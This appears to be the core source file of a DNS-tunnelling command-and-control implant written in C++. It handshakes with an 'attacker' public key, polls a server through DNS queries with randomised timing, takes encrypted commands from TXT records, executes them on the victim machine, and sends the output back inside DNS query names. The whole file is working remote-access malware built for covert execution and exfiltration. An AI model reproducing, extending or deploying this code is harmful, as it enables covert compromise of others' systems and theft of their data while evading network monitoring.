#include "AgentCore.hpp"
#include <iostream>
AgentCore::AgentCore(const AgentConfig &config)
    : m_config(config), m_network(config.serverIp, config.serverPort),
      m_currentState(AgentState::Handshaking), m_ackRetries(0),
      m_hsPollCount(0) {
  m_targetPubKey = m_config.attackerPublicKeyStr;

  m_lastPollTime = std::chrono::steady_clock::now() - std::chrono::seconds(5);
  m_lastHeartbeatTime = std::chrono::steady_clock::now();

  if (!m_network.InitializeSocket()) {
    throw std::runtime_error(
        "CRITICAL ERROR: Failed to initialize UDP socket!");
  }
}

void AgentCore::SendPoll() {
  try {
    std::vector<uint8_t> pollMessage = DnsBuilder::buildDnsPollQuery();
    m_network.Send(pollMessage);
  } catch (const std::exception &) {
    return;
  }
}

void AgentCore::SendHeartbeat() {
  try {
    std::vector<uint8_t> heartbeatMessage =
        DnsBuilder::buildDnsHeartbeatQuery();
    m_network.Send(heartbeatMessage);
  } catch (const std::exception &) {
    return;
  }
}

void AgentCore::PerformHandshake() {
  try {
    CryptoCore::HandshakeInitResult handshakeMessage =
        CryptoCore::handshakeInitiate();
    if (!handshakeMessage.success) {
      return;
    }

    std::vector<uint8_t> payload =
        Utils::encodeToBytes(handshakeMessage.payloadText);

    DnsBuilder::DnsMessageResult dnsMessage =
        DnsBuilder::buildDnsMessage(payload, m_config.chunkSize);

    if (dnsMessage.dnsPackets.empty()) {
      return;
    }

    m_victimEphPrivKey = handshakeMessage.privKeyPem;
    m_sentChunks.clear();

    uint16_t index = 0;
    for (const std::vector<uint8_t> &packet : dnsMessage.dnsPackets) {
      m_sentChunks[index] = packet;
      m_network.Send(packet);
      index++;
      std::this_thread::sleep_for(std::chrono::milliseconds(50));
    }

    m_handshakeInFlight = true;
    m_handshakeSentTime = std::chrono::steady_clock::now();
  } catch (const std::exception &) {
    return;
  }
}

void AgentCore::SendSingleFragment(const std::vector<uint8_t> &fragBytes) {
  try {
    std::string domainName = CvcCodec::encodeBytesToDomain(fragBytes);
    uint16_t transactionId = DnsBuilder::getRandomTransactionId();
    uint16_t qType = DnsBuilder::getRandomQType();
    std::vector<uint8_t> dnsPacket =
        DnsBuilder::buildRawDnsQuery(domainName, qType, transactionId);
    m_network.Send(dnsPacket);
  } catch (const std::exception &) {
    return;
  }
}

bool AgentCore::SendMessageComplete(const std::vector<uint8_t> &messageBytes) {
  try {
    if (m_currentState == AgentState::Handshaking) {
      return false;
    }

    std::vector<uint8_t> compressedMessage =
        CompressionEngine::Compress(messageBytes);
    if (compressedMessage.empty()) {
      return false;
    }

    std::vector<uint8_t> keyBytes(m_currentSessionKey.begin(),
                                  m_currentSessionKey.end());

    CryptoCore::CryptoResult encResult =
        CryptoCore::encryptSymmetric(compressedMessage, keyBytes);

    if (!encResult.success) {
      return false;
    }

    DnsBuilder::DnsMessageResult dnsMessage =
        DnsBuilder::buildDnsMessage(encResult.data, m_config.chunkSize);

    if (dnsMessage.dnsPackets.empty()) {
      return false;
    }

    m_sentChunks.clear();
    uint16_t index = 0;

    for (const std::vector<uint8_t> &packet : dnsMessage.dnsPackets) {
      m_sentChunks[index] = packet;
      m_network.Send(packet);
      index++;
      std::this_thread::sleep_for(std::chrono::milliseconds(20));
    }

    return true;
  } catch (const std::exception &) {
    return false;
  }
}

void AgentCore::ExecuteAndRespond(const std::string &commandStr) {
  std::string commandResult = CommandExecutor::ExecuteCommand(commandStr);
  SendMessageComplete(Utils::encodeToBytes(commandResult));
}

void AgentCore::ResendChunks(const std::string &missingIndexesStr) {
  std::vector<std::string> missingIndexes =
  Utils::splitString(missingIndexesStr, ',');
  
  for (const std::string &indexStr : missingIndexes) {
    try {
      std::cout<<"resending chunk"<<indexStr<<"\n";
      if (indexStr.empty())
        continue;
      uint16_t idx = static_cast<uint16_t>(std::stoi(indexStr));

      if (m_sentChunks.find(idx) != m_sentChunks.end()) {
        std::cout << "[+] Found & Resending chunk " << idx << "\n";
        m_network.Send(m_sentChunks[idx]);
        std::this_thread::sleep_for(std::chrono::milliseconds(20));
      } else {
        std::cout << "[-] FATAL: Chunk " << idx << " is MISSING from Agent memory!\n";
      }
    } catch (const std::exception &e) {
      std::cerr << "Exception caught: " << e.what() << '\n';
      continue;
    }
  }
}

std::vector<uint8_t>
AgentCore::ExtractTxtPayload(const std::vector<uint8_t> &dnsResponseBytes) {
  if (dnsResponseBytes.size() < 12) {
    return {};
  }

  try {
    uint16_t qdcount = (dnsResponseBytes[4] << 8) | dnsResponseBytes[5];
    uint16_t ancount = (dnsResponseBytes[6] << 8) | dnsResponseBytes[7];

    size_t offset = 12;

    auto skipName = [&]() {
      while (offset < dnsResponseBytes.size()) {
        uint8_t len = dnsResponseBytes[offset];

        if (len == 0) {
          offset++;
          break;
        }

        if ((len & 0xC0) == 0xC0) {
          offset += 2;
          break;
        }

        offset += len + 1;
      }
    };

    for (uint16_t i = 0; i < qdcount; ++i) {
      skipName();
      offset += 4;
    }

    std::string concatB64;

    for (uint16_t i = 0; i < ancount; ++i) {
      if (offset >= dnsResponseBytes.size()) {
        break;
      }

      skipName();

      if (offset + 10 > dnsResponseBytes.size()) {
        break;
      }

      uint16_t type =
          (dnsResponseBytes[offset] << 8) | dnsResponseBytes[offset + 1];
      offset += 2;

      offset += 2;

      offset += 4;

      uint16_t rdlength =
          (dnsResponseBytes[offset] << 8) | dnsResponseBytes[offset + 1];
      offset += 2;

      if (offset + rdlength > dnsResponseBytes.size()) {
        break;
      }

      if (type == 16) {
        size_t rdataOffset = offset;
        size_t rdataEnd = offset + rdlength;

        while (rdataOffset < rdataEnd) {
          uint8_t txtLen = dnsResponseBytes[rdataOffset];
          rdataOffset++;

          if (rdataOffset + txtLen > rdataEnd) {
            break;
          }

          concatB64.append(reinterpret_cast<const char *>(
                               dnsResponseBytes.data() + rdataOffset),
                           txtLen);

          rdataOffset += txtLen;
        }
      }

      offset += rdlength;
    }

    if (concatB64.empty()) {
      return {};
    }

    std::string decodedStr;

    CryptoPP::StringSource ss(
        concatB64, true,
        new CryptoPP::Base64Decoder(new CryptoPP::StringSink(decodedStr)));

    return std::vector<uint8_t>(decodedStr.begin(), decodedStr.end());
  } catch (const std::exception &) {
    return {};
  }
}

void AgentCore::HandleHandshakeResponse(const std::vector<uint8_t> &payload) {
  try {
    if (payload.size() < 100) {
      return;
    }

    if (m_currentState != AgentState::Handshaking ||
        m_victimEphPrivKey.empty() || m_targetPubKey.empty()) {
      return;
    }

    CryptoCore::HandshakeVerifyResult hsResult = CryptoCore::handshakeVerify(
        payload, m_victimEphPrivKey, m_targetPubKey);

    if (hsResult.success) {
      m_currentSessionKey =
          std::string(hsResult.masterKey.begin(), hsResult.masterKey.end());

      m_victimEphPrivKey.clear();
      m_hsPollCount = 0;
      m_handshakeInFlight = false;
      m_currentState = AgentState::Idle;

      std::string readyMsg = "SESSION_READY";
      std::vector<uint8_t> readyBytes(readyMsg.begin(), readyMsg.end());
      SendMessageComplete(readyBytes);
    }
  } catch (const std::exception &) {
    return;
  }
}

void AgentCore::HandleCommandResponse(const std::vector<uint8_t> &payload) {
  try {
    if (payload.size() < 28){
      return;
    }

    std::vector<uint8_t> keyBytes(m_currentSessionKey.begin(),
                                  m_currentSessionKey.end());

    CryptoCore::CryptoResult decResult =
        CryptoCore::decryptSymmetric(payload, keyBytes);

    if (!decResult.success) {
      std::cout<<"decryption failed.\n";
      return;
    }

    std::string plainText = Utils::decodeBytes(decResult.data);

    if (plainText == "ACK") {
      m_sentChunks.clear();
      m_currentState = AgentState::Idle;
      m_ackRetries = 0;
    } else if (plainText.find("RESEND:") == 0) {
      std::cout << plainText << "\n";
      ResendChunks(plainText.substr(7));

      m_currentState = AgentState::WaitingAck;
      m_ackRetries = 0;
    } else {
      std::vector<uint8_t> decompressed =
          CompressionEngine::Decompress(decResult.data);

      std::string cmdText;
      if (!decompressed.empty()) {
        cmdText = Utils::decodeBytes(decompressed);
      } else {
        cmdText = plainText;
      }
      std::cout<<cmdText;

      if (cmdText.empty()) {
        std::cout<<"empty command\n";
        return;
      }

      ExecuteAndRespond(cmdText);

      m_currentState = AgentState::WaitingAck;
      m_ackRetries = 0;
    }
  } catch (const std::exception &e) {
    std::cerr << "Exception caught: " << e.what() << '\n';
    return;
  }
}

void AgentCore::ProcessIncomingPacket(const std::vector<uint8_t> &packetBytes) {
  try {
    if (packetBytes.size() <= 12) {
      return;
    }

    std::vector<uint8_t> payload = ExtractTxtPayload(packetBytes);

    if (payload.empty()) {
      return;
    }

    if (m_currentState == AgentState::Handshaking) {
      HandleHandshakeResponse(payload);
    } else {
      HandleCommandResponse(payload);
    }
  } catch (const std::exception &) {
    return;
  }
}

void AgentCore::Run() {
  PerformHandshake();

  std::random_device rd;
  std::mt19937 gen(rd());
  std::uniform_int_distribution<> jitterDist(-1, 1);

  while (true) {
    auto now = std::chrono::steady_clock::now();

    if (!m_currentSessionKey.empty()) {
      auto hbDuration = std::chrono::duration_cast<std::chrono::seconds>(
                            now - m_lastHeartbeatTime)
                            .count();
      if (hbDuration >= m_config.heartbeatInterval) {
        SendHeartbeat();
        m_lastHeartbeatTime = now;
      }
    }

    int baseInterval = (m_currentState == AgentState::Idle)
                           ? m_config.pollIntervalIdle
                           : m_config.pollIntervalFast;

    int pollInterval = std::max(1, baseInterval + jitterDist(gen));

    auto pollDuration =
        std::chrono::duration_cast<std::chrono::seconds>(now - m_lastPollTime)
            .count();
    if (pollDuration >= pollInterval) {
      SendPoll();
      m_lastPollTime = now;

      if (m_currentState == AgentState::Handshaking) {
        m_hsPollCount++;

        if (m_handshakeInFlight) {
          auto hsSentDuration =
              std::chrono::duration_cast<std::chrono::seconds>(
                  now - m_handshakeSentTime)
                  .count();
          if (hsSentDuration >= 30) {
            m_handshakeInFlight = false;
          }
        }

        if (m_hsPollCount >= m_config.maxHsRetries && !m_handshakeInFlight) {
          PerformHandshake();
          m_hsPollCount = 0;
        }
      } else if (m_currentState == AgentState::WaitingAck) {
        m_ackRetries++;
        if (m_ackRetries >= m_config.maxAckRetries) {
          m_sentChunks.clear();
          m_currentState = AgentState::Idle;
          m_ackRetries = 0;
        }
      }
    }

    std::vector<uint8_t> incomingPacket = m_network.Receive(1000);

    if (!incomingPacket.empty()) {
      ProcessIncomingPacket(incomingPacket);
    }
  }
}